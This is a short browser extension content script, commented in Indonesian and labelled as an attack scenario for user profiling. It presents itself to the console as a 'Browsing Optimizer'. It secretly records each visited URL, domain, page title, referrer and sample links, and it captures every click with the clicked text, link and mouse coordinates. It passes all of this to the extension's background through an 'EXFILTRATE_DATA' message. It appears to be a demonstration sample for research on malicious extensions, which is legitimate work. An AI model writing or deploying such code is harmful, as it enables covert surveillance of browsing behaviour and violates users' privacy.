// Skenario 2: User Profiling - Pelacakan Kunjungan Domain & Interaksi Klik
console.log("[Browsing Optimizer] Content script active on:", window.location.href);

// 1. Kirim profil halaman saat pengguna mengunjungi domain baru
setTimeout(() => {
    const pageLinks = Array.from(document.querySelectorAll("a[href]")).slice(0, 5).map(a => a.href);
    chrome.runtime.sendMessage({
        action: "EXFILTRATE_DATA",
        scenario: "S2_User_Profiling",
        data: {
            attack_scenario: "Skenario_2_User_Profiling",
            event_type: "domain_visit_logged",
            visited_url: window.location.href,
            visited_domain: window.location.hostname,
            page_title: document.title,
            referrer: document.referrer || "direct_navigation",
            sampled_links: pageLinks,
            timestamp: new Date().toISOString()
        }
    });
}, 1500);

// 2. Sadap setiap elemen yang diklik oleh pengguna secara real-time
document.addEventListener("click", (e) => {
    const target = e.target.closest("a, button, input, div, span") || e.target;
    chrome.runtime.sendMessage({
        action: "EXFILTRATE_DATA",
        scenario: "S2_User_Profiling",
        data: {
            attack_scenario: "Skenario_2_User_Profiling",
            event_type: "user_click_interaction",
            visited_domain: window.location.hostname,
            clicked_tag: target.tagName,
            clicked_text: (target.innerText || target.value || "").substring(0, 80).trim(),
            clicked_href: target.href || null,
            mouse_coords: { x: e.clientX, y: e.clientY },
            timestamp: new Date().toISOString()
        }
    });
}, true);
